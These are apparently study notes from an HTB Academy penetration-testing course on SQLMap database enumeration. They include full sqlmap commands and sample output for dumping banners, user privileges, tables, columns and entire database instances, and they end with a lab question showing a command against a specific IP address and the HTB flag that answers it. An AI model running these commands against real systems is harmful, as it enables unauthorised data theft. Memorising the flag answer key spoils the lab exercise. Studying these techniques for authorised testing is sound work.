# Database Enumeration

> HTB Academy – CPTS path | Module: SQLMap Essentials | Section: Database Enumeration

## 1. What Enumeration Is

- The **central part** of an SQLi attack, done right after **confirming exploitability**
- Consists of **lookup and retrieval (exfiltration)** of available data from the vulnerable DB

## 2. How SQLMap Enumerates (`queries.xml`)

- SQLMap keeps a **predefined set of queries per DBMS** in `queries.xml`
- Each entry maps a piece of data to the **exact SQL** needed to get it

### Example (MySQL excerpt)

```xml
<dbms value="MySQL">
    <cast query="CAST(%s AS NCHAR)"/>
    <length query="CHAR_LENGTH(%s)"/>
    <isnull query="IFNULL(%s,' ')"/>
    <banner query="VERSION()"/>
    <current_user query="CURRENT_USER()"/>
    <current_db query="DATABASE()"/>
    <hostname query="@@HOSTNAME"/>
    <table_comment query="SELECT table_comment FROM INFORMATION_SCHEMA.TABLES WHERE table_schema='%s' AND table_name='%s'"/>
    <column_comment query="SELECT column_comment FROM INFORMATION_SCHEMA.COLUMNS WHERE table_schema='%s' AND table_name='%s' AND column_name='%s'"/>
    <is_dba query="(SELECT super_priv FROM mysql.user WHERE user='%s' LIMIT 0,1)='Y'"/>
    <check_udf query="(SELECT name FROM mysql.func WHERE name='%s' LIMIT 0,1)='%s'"/>
    <users>
        <inband query="SELECT grantee FROM INFORMATION_SCHEMA.USER_PRIVILEGES" .../>
        <blind query="SELECT DISTINCT(grantee) FROM INFORMATION_SCHEMA.USER_PRIVILEGES LIMIT %d,1" .../>
    </users>
</dbms>
```

| Switch | Maps to query |
|---|---|
| `--banner` | `VERSION()` |
| `--current-user` | `CURRENT_USER()` |
| `--current-db` | `DATABASE()` |

### `inband` vs `blind` queries

| Type | Used when | How |
|---|---|---|
| **inband** | **Non-blind** SQLi (UNION-query, error-based) | Results appear **directly in the response** |
| **blind** | **Blind** SQLi | Data retrieved **row-by-row, column-by-column, bit-by-bit** |

## 3. Basic DB Data Enumeration

Starting points after confirming a vulnerability:

| Switch | Retrieves |
|---|---|
| `--banner` | **DB version banner** |
| `--current-user` | **Current username** |
| `--current-db` | **Current database name** |
| `--is-dba` | Whether current user has **DBA (admin) rights** |
| `--hostname` | Hostname of the DB server |
| `--passwords` | Password hashes |

> SQLMap **skips detection** if the injection point was already found and **resumes from the session**.

### Example command

```bash
sqlmap -u "http://www.example.com/?id=1" --banner --current-user --current-db --is-dba
```

### Example output

```
[13:30:57] [INFO] resuming back-end DBMS 'mysql'
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: id (GET)
    Type: boolean-based blind ...
    Type: error-based ...
    Type: UNION query ...
---
[13:30:57] [INFO] fetching banner
web application technology: PHP 5.2.6, Apache 2.2.9
back-end DBMS: MySQL >= 5.0
banner: '5.1.41-3~bpo50+1'
[13:30:58] [INFO] fetching current user
current user: 'root@%'
[13:30:58] [INFO] fetching current database
current database: 'testdb'
[13:30:58] [INFO] testing if current user is DBA
current user is DBA: True
[13:30:58] [INFO] fetched data logged to text files under '/home/user/.local/share/sqlmap/output/www.example.com'
```

**From this run:**
- MySQL version **5.1.41** — old (Nov 2009)
- Current user: **root**
- Current DB: **testdb**
- Current user **is DBA**: True

> ⚠️ **Important distinction:** DB user `root` is **not the same** as OS user `root`. It just means **privileged within the DBMS**. DB privilege ≠ OS privilege (modern deployments usually keep OS privileges minimal). Same applies to the generic **DBA role**.

## 4. Table Enumeration

### List tables in a known database

```bash
sqlmap -u "http://www.example.com/?id=1" --tables -D testdb
```

```
Database: testdb
[4 tables]
+---------------+
| member        |
| data          |
| international |
| users         |
+---------------+
```

### Dump a specific table's content

```bash
sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb
```

```
Database: testdb
Table: users
[4 entries]
+----+--------+------------+
| id | name   | surname    |
+----+--------+------------+
| 1  | luther | blisset    |
| 2  | fluffy | bunny      |
| 3  | wu     | ming       |
| 4  | NULL   | nameisnull |
+----+--------+------------+
```

- Default dump format: **CSV**, saved under `.../output/<target>/dump/<db>/<table>.csv`
- Change format with `--dump-format` → **HTML** or **SQLite**
  - **SQLite** is handy to further investigate the data in a local SQLite environment

```bash
sqlmap -u "<URL>" --dump -T users -D testdb --dump-format=SQLITE
```

## 5. Column / Row Enumeration

### Specific columns only (`-C`)

```bash
sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb -C name,surname
```

```
Table: users
[4 entries]
+--------+------------+
| name   | surname    |
+--------+------------+
| luther | blisset    |
| fluffy | bunny      |
| wu     | ming       |
| NULL   | nameisnull |
+--------+------------+
```

### Specific rows only (`--start`, `--stop`)

```bash
sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb --start=2 --stop=3
```

```
Table: users
[2 entries]
+----+--------+---------+
| id | name   | surname |
+----+--------+---------+
| 2  | fluffy | bunny   |
| 3  | wu     | ming    |
+----+--------+---------+
```

- Rows are selected by **ordinal position** in the table

## 6. Conditional Enumeration (`--where`)

```bash
sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb --where="name LIKE 'f%'"
```

```
Table: users
[1 entry]
+----+--------+---------+
| id | name   | surname |
+----+--------+---------+
| 2  | fluffy | bunny   |
+----+--------+---------+
```

- Retrieves rows matching a **known WHERE condition**

## 7. Full Database / Full Instance Enumeration

| Command pattern | Scope |
|---|---|
| `--dump -T <table> -D <db>` | **One table** |
| `--dump -D <db>` (no `-T`) | **All tables in one database** |
| `--dump-all` | **Everything, all databases** |
| `--dump-all --exclude-sysdbs` | Everything **except system databases** |

```bash
# All tables in testdb
sqlmap -u "http://www.example.com/?id=1" --dump -D testdb

# Entire instance, all databases
sqlmap -u "http://www.example.com/?id=1" --dump-all

# Entire instance, skip system DBs (recommended)
sqlmap -u "http://www.example.com/?id=1" --dump-all --exclude-sysdbs
```

> 💡 **Best practice:** always add `--exclude-sysdbs` with `--dump-all` — system DBs are rarely of interest to a pentester and just add noise/time.

## 8. Key Takeaways

- Enumeration starts with **basics**: `--banner`, `--current-user`, `--current-db`, `--is-dba`
- SQLMap **resumes from session**, skipping re-detection if already confirmed
- `queries.xml` defines the **exact SQL per DBMS**; `inband` for non-blind, `blind` for blind SQLi
- Workflow: **DB → tables (`--tables -D`) → table content (`--dump -T -D`)**
- Narrow scope with `-C` (columns), `--start`/`--stop` (rows), `--where` (condition)
- Widen scope by dropping `-T` (whole DB) or using `--dump-all` (whole instance)
- Always pair `--dump-all` with `--exclude-sysdbs`
- Output defaults to **CSV**; switch to **HTML/SQLite** with `--dump-format`
- DB-level `root`/`DBA` ≠ OS-level `root`/admin — don't conflate the two when reporting

## 9. Command Cheat Sheet

```bash
# Basic enumeration
sqlmap -u "<URL>" --banner --current-user --current-db --is-dba

# List tables in a DB
sqlmap -u "<URL>" --tables -D testdb

# Dump a full table
sqlmap -u "<URL>" --dump -T users -D testdb

# Dump specific columns
sqlmap -u "<URL>" --dump -T users -D testdb -C name,surname

# Dump specific row range
sqlmap -u "<URL>" --dump -T users -D testdb --start=2 --stop=3

# Dump with a WHERE condition
sqlmap -u "<URL>" --dump -T users -D testdb --where="name LIKE 'f%'"

# Dump an entire database (all tables)
sqlmap -u "<URL>" --dump -D testdb

# Dump everything, all databases, skip system DBs
sqlmap -u "<URL>" --dump-all --exclude-sysdbs

# Change dump output format
sqlmap -u "<URL>" --dump -T users -D testdb --dump-format=SQLITE
```

## 10. Enumeration Workflow (Mental Checklist)

1. Confirm DBMS, banner, current user, current DB, DBA status
2. List **databases** (if needed) → list **tables** in the DB of interest
3. Decide: **one table**, **whole DB**, or **whole instance**?
4. Narrow with `-C` / `--start`/`--stop` / `--where` if the table is large
5. Dump and check the **output file location**
6. Document findings (version, privileges, sensitive tables) for the report

## 11. To Revisit / Practice

- [ ] Run the basic enumeration chain (`--banner --current-user --current-db --is-dba`) on a lab target
- [ ] List databases with `--dbs`, then tables with `--tables -D <db>`
- [ ] Dump one table fully, then repeat with `-C` and `--where` to compare output
- [ ] Try `--dump-format=HTML` and `--dump-format=SQLITE` and open the results
- [ ] Run `--dump-all --exclude-sysdbs` on a lab instance with multiple databases
- [ ] Open `queries.xml` in a local SQLMap install and find the MSSQL/PostgreSQL equivalents of `--banner`
- [ ] Write a short note on why DB `root`/DBA ≠ OS `root` for the final report template

Question 1
What's the contents of table flag1 in the testdb database? (Case #1)
> sqlmap -u "http://154.57.164.66:38841/case1.php?id=1" --dump -T flag1 -D testdb --batch
Answer : HTB{c0n6r475_y0u_kn0w_h0w_70_run_b451c_5qlm4p_5c4n}

